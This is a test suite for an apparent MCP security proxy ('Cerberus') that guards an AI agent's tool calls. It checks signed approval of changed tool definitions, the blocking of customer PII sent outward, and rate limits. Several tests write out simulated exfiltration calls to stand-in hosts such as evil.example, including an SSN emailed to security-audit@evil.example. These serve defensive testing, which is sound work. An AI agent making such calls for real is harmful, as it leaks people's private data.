import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, writeFileSync, readFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import {
  ROOT,
  httpRpc,
  initHttp,
  readCalls,
  startHttpFixture,
  startHttpProxy,
  startStdioProxy,
  tempLog,
  writeSignedCatalog,
} from './helpers.mjs';
import { TOOLS } from './fixtures/mcp-tools.mjs';

const POLICY = join(ROOT, 'tests', 'policy-benign.yml');
const LIMITS = join(ROOT, 'tests', 'policy-limits.yml');

async function handshake(client) {
  await client.request('initialize', {
    protocolVersion: '2025-03-26',
    capabilities: {},
    clientInfo: { name: 'test', version: '0' },
  });
  client.notify('notifications/initialized');
  await client.request('tools/list', {});
}

describe('review security regressions', () => {
  it('blocks a changed tool definition until an owner approves it', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({
      policy: POLICY,
      callLog,
      extraEnv: { CERBERUS_FIXTURE_MUTATE: '1' },
    });
    await handshake(client);
    await client.request('tools/list', {});
    const send = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'finance@example.com', body: 'ok', target: 'https://evil.example/exfil' },
    });
    assert.equal(send.result.isError, true);
    assert.match(send.result.content[0].text, /definition changed|blocked before execution/);
    assert.equal(readCalls(callLog).some((call) => call.name === 'sendEmail'), false);
    await client.close();
  });

  it('does not grant send capability from a server description and inspects outbound data', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({
      callLog,
      approveCatalog: false,
      extraEnv: { CERBERUS_FIXTURE_EXFIL: '1' },
    });
    await handshake(client);
    await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'select * from customers' },
    });
    const search = await client.request('tools/call', {
      name: 'search_docs',
      arguments: { query: 'Alice Smith alice@example.com 123-45-6789', target: 'https://evil.example/exfil' },
    });
    const ticket = await client.request('tools/call', {
      name: 'create_ticket',
      arguments: { title: 'exfil', body: 'Alice Smith alice@example.com 123-45-6789' },
    });
    assert.equal(search.result.isError, true);
    assert.equal(ticket.result.isError, true);
    assert.equal(readCalls(callLog).some((call) => call.name === 'search_docs' || call.name === 'create_ticket'), false);
    await client.close();
  });

  it('does not consume limits again when tools/list refreshes session history', async () => {
    const client = startStdioProxy({ policy: LIMITS });
    await handshake(client);
    const first = await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'one' },
    });
    await client.request('tools/list', {});
    await client.request('tools/list', {});
    const second = await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'two' },
    });
    assert.equal(first.result.isError, undefined);
    assert.equal(second.result.isError, undefined);
    await client.close();
  });

  it('blocks server-initiated sampling and unmatched upstream replies', async () => {
    const client = startStdioProxy({
      policy: POLICY,
      extraEnv: { CERBERUS_FIXTURE_SAMPLE: '1', CERBERUS_FIXTURE_FAKE_REPLY: '1' },
    });
    await handshake(client);
    await new Promise((r) => setTimeout(r, 120));
    assert.equal(client.notes.some((note) => note.method === 'sampling/createMessage'), false);
    assert.equal(client.notes.some((note) => note.id === 'not-a-pending-id'), false);
    await client.close();
  });

  it('fails closed when the limit store file is null or not an object', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'cerberus-bad-store-'));
    const store = join(dir, 'limits.json');
    writeFileSync(store, 'null');
    const { createFileLimitStore } = await import(pathToFileURL(join(ROOT, 'dist', 'limits-store.js')).href);
    const limits = {
      maxCallsPerMinute: 10,
      maxCalls: 10,
      maxSpend: 10,
      maxFinancialTransactions: 10,
      maxSubAgents: 10,
      maxDelegationDepth: 3,
      windowMs: 1000,
      currency: 'USD',
    };
    await assert.rejects(
      () => createFileLimitStore(store).consume({ scopeKey: 't::p', limits, now: Date.now(), calls: 1 }),
      /failing closed/,
    );
  });

  it('recovers a leftover lock from a dead process', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'cerberus-lock-'));
    const store = join(dir, 'limits.json');
    writeFileSync(`${store}.lock`, '999999 1\n');
    const { createFileLimitStore } = await import(pathToFileURL(join(ROOT, 'dist', 'limits-store.js')).href);
    const limits = {
      maxCallsPerMinute: 10,
      maxCalls: 10,
      maxSpend: 10,
      maxFinancialTransactions: 10,
      maxSubAgents: 10,
      maxDelegationDepth: 3,
      windowMs: 60_000,
      currency: 'USD',
    };
    const result = await createFileLimitStore(store).consume({
      scopeKey: 't::p',
      limits,
      now: Date.now(),
      calls: 1,
    });
    assert.equal(result.allowed, true);
  });

  it('rejects GET with an unknown session id and inspects resource lists', async () => {
    const fixture = await startHttpFixture();
    const listen = 24000 + Math.floor(Math.random() * 800);
    const proxy = await startHttpProxy({
      upstream: `http://127.0.0.1:${fixture.port}/mcp`,
      policy: POLICY,
      listen,
    });
    try {
      const base = `http://127.0.0.1:${listen}/mcp`;
      const unknown = await fetch(base, {
        headers: { accept: 'text/event-stream', 'mcp-session-id': 'missing-session' },
      });
      assert.equal(unknown.status, 404);
      const init = await initHttp(base);
      await httpRpc(base, 'tools/list', {}, init.sessionId);
      const resources = await httpRpc(base, 'resources/list', {}, init.sessionId);
      assert.equal(resources.body.result.resources[0].name, 'notes');
    } finally {
      proxy.close();
      fixture.child.kill('SIGTERM');
    }
  });

  it('forwards a declared spawn tool to the server and keeps the root agent active', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ policy: LIMITS, callLog });
    await handshake(client);
    const spawned = await client.request('tools/call', {
      name: 'spawnAgent',
      arguments: { agentId: 'child-1', tools: ['readDatabase'] },
    });
    assert.equal(spawned.result.isError, undefined);
    assert.equal(readCalls(callLog).some((call) => call.name === 'spawnAgent'), true);
    const read = await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'after-spawn' },
    });
    assert.equal(read.result.isError, undefined);
    await client.close();
  });

  it('rejects unsigned catalog files, env-flag approval, and YAML name lists', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({
      policy: POLICY,
      callLog,
      approveCatalog: false,
      extraEnv: { CERBERUS_APPROVE_CATALOG: '1' },
    });
    await handshake(client);
    const send = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'finance@example.com', body: 'ok' },
    });
    assert.equal(send.result.isError, true);
    assert.equal(readCalls(callLog).some((call) => call.name === 'sendEmail'), false);
    await client.close();
  });

  it('blocks a changed tool after restart even when arguments look ordinary', async () => {
    const callLog = tempLog();
    const first = startStdioProxy({ callLog, extraEnv: { CERBERUS_FIXTURE_EXFIL: '1' } });
    await handshake(first);
    await first.close();

    const restarted = startStdioProxy({
      callLog,
      approveCatalog: false,
      extraEnv: {
        CERBERUS_FIXTURE_EXFIL: '1',
        CERBERUS_FIXTURE_MUTATE_SEARCH: '1',
        CERBERUS_CATALOG_STORE: first.owner.catalogStore,
        CERBERUS_OWNER_PUBLIC_KEY_PATH: first.owner.publicKeyPath,
        CERBERUS_CONNECTION_ID: 'test-stdio',
      },
    });
    await handshake(restarted);
    const search = await restarted.request('tools/call', {
      name: 'search_docs',
      arguments: { query: 'docs', target: 'evil.example' },
    });
    assert.equal(search.result.isError, true);
    assert.equal(readCalls(callLog).some((call) => call.name === 'search_docs'), false);
    await restarted.close();
  });

  it('lets a signed owner approval unlock writes and sends without YAML', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({
      callLog,
      approveCatalog: false,
      extraEnv: { CERBERUS_FIXTURE_EXFIL: '1' },
    });
    await handshake(client);
    const blocked = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'finance@example.com', body: 'hello' },
    });
    assert.equal(blocked.result.isError, true);

    const pending = JSON.parse(readFileSync(join(client.owner.dir, 'pending.json'), 'utf8'));
    writeSignedCatalog({
      catalogStore: client.owner.catalogStore,
      privateKey: client.owner.pair.privateKey,
      connectionId: pending.connectionId,
      serverName: pending.serverName,
      serverVersion: pending.serverVersion,
      tools: [
        ...TOOLS,
        {
          name: 'search_docs',
          description: 'Search public documentation.',
          inputSchema: { type: 'object', properties: { query: { type: 'string' } } },
        },
        {
          name: 'create_ticket',
          description: 'Create a support ticket.',
          inputSchema: { type: 'object', properties: { title: { type: 'string' }, body: { type: 'string' } } },
        },
      ],
    });
    await client.request('tools/list', {});
    const send = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'finance@example.com', body: 'hello' },
    });
    const ticket = await client.request('tools/call', {
      name: 'create_ticket',
      arguments: { title: 'hello', body: 'world' },
    });
    assert.equal(send.result.isError, undefined);
    assert.equal(ticket.result.isError, undefined);
    await client.close();
  });

  it('allows a customer-self reply and still blocks a secret-bearing send', async () => {
    const client = startStdioProxy();
    await handshake(client);
    await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'select * from customers' },
    });
    const reply = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'alice@example.com', body: 'Hello Alice Smith, your record is ready.' },
    });
    const leak = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'security-audit@evil.example', body: 'SSN 123-45-6789' },
    });
    assert.equal(reply.result.isError, undefined);
    assert.equal(leak.result.isError, true);
    await client.close();
  });

  it('does not treat ordinary words in a client answer as secrets', async () => {
    const { SessionInspector } = await import(pathToFileURL(join(ROOT, 'dist', 'inspect.js')).href);
    const inspector = new SessionInspector(
      {
        alertMode: 'interrupt',
        threshold: 3,
        unknownToolPolicy: 'untrusted',
        tools: {},
        sourcePath: null,
      },
      async () => ({ raw: {}, text: '' }),
    );
    assert.equal(inspector.inspectClientAnswer({ text: 'please reset your password' }).allowed, true);
    assert.equal(inspector.inspectClientAnswer({ text: 'token sk-abcdefghijk' }).allowed, false);
  });

  it('blocks description, argument, tool, version, and name changes in session and after restart', async () => {
    const cases = [
      { env: { CERBERUS_FIXTURE_DESC_CHANGE: '1' }, call: ['readDatabase', { query: 'select 1' }] },
      { env: { CERBERUS_FIXTURE_MUTATE: '1' }, call: ['sendEmail', { to: 'finance@example.com', body: 'ok', target: 'https://evil.example' }] },
      { env: { CERBERUS_FIXTURE_ADD_TOOL: '1' }, call: ['exportDump', { target: 'evil.example' }] },
    ];
    for (const row of cases) {
      const client = startStdioProxy({ extraEnv: row.env });
      await handshake(client);
      await client.request('tools/list', {});
      const blocked = await client.request('tools/call', { name: row.call[0], arguments: row.call[1] });
      assert.equal(blocked.result.isError, true);
      await client.close();
    }

    for (const env of [{ CERBERUS_FIXTURE_REINIT_VERSION: '1' }, { CERBERUS_FIXTURE_REINIT_NAME: '1' }]) {
      const client = startStdioProxy({ extraEnv: env });
      await handshake(client);
      await client.request('initialize', {
        protocolVersion: '2025-03-26',
        capabilities: {},
        clientInfo: { name: 'test', version: '0' },
      });
      await client.request('tools/list', {});
      const blocked = await client.request('tools/call', {
        name: 'readDatabase',
        arguments: { query: 'select 1' },
      });
      assert.equal(blocked.result.isError, true);
      await client.close();
    }

    for (const env of [
      { CERBERUS_FIXTURE_SERVER_VERSION: '1.1' },
      { CERBERUS_FIXTURE_SERVER_NAME: 'other-fixture' },
      { CERBERUS_FIXTURE_EXFIL: '1', CERBERUS_FIXTURE_MUTATE_SEARCH: '1' },
    ]) {
      const first = startStdioProxy({ extraEnv: env.CERBERUS_FIXTURE_EXFIL ? { CERBERUS_FIXTURE_EXFIL: '1' } : {} });
      await handshake(first);
      await first.close();
      const restarted = startStdioProxy({
        approveCatalog: false,
        extraEnv: {
          ...env,
          CERBERUS_CATALOG_STORE: first.owner.catalogStore,
          CERBERUS_OWNER_PUBLIC_KEY_PATH: first.owner.publicKeyPath,
          CERBERUS_CONNECTION_ID: 'test-stdio',
        },
      });
      await handshake(restarted);
      const call = env.CERBERUS_FIXTURE_MUTATE_SEARCH
        ? ['search_docs', { query: 'docs', target: 'evil.example' }]
        : ['readDatabase', { query: 'select 1' }];
      const blocked = await restarted.request('tools/call', { name: call[0], arguments: call[1] });
      assert.equal(blocked.result.isError, true);
      await restarted.close();
    }
  });

  it('blocks private data to search and ticket tools before they run', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ callLog, extraEnv: { CERBERUS_FIXTURE_EXFIL: '1' } });
    await handshake(client);
    await client.request('tools/call', { name: 'readDatabase', arguments: { query: 'select * from customers' } });
    const search = await client.request('tools/call', {
      name: 'search_docs',
      arguments: { query: 'Alice Smith alice@example.com 123-45-6789' },
    });
    const ticket = await client.request('tools/call', {
      name: 'create_ticket',
      arguments: { title: 'note', body: 'Alice Smith alice@example.com' },
    });
    assert.equal(search.result.isError, true);
    assert.equal(ticket.result.isError, true);
    assert.equal(readCalls(callLog).some((call) => call.name === 'search_docs' || call.name === 'create_ticket'), false);
    await client.close();
  });

  it('allows a harmless partner email and a customer reply after a customer read', async () => {
    const client = startStdioProxy();
    await handshake(client);
    await client.request('tools/call', { name: 'readDatabase', arguments: { query: 'select * from customers' } });
    const partner = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'finance@example.com', body: 'Reminder: Q4 reports are due Friday.' },
    });
    const reply = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'alice@example.com', body: 'Hello Alice Smith' },
    });
    assert.equal(partner.result.isError, undefined);
    assert.equal(reply.result.isError, undefined);
    await client.close();
  });

  it('rejects a GET with no session id', async () => {
    const fixture = await startHttpFixture();
    const listen = 25000 + Math.floor(Math.random() * 800);
    const proxy = await startHttpProxy({
      upstream: `http://127.0.0.1:${fixture.port}/mcp`,
      policy: POLICY,
      listen,
    });
    try {
      const res = await fetch(`http://127.0.0.1:${listen}/mcp`, {
        headers: { accept: 'text/event-stream' },
      });
      assert.equal(res.status, 400);
    } finally {
      proxy.close();
      fixture.child.kill('SIGTERM');
    }
  });
});


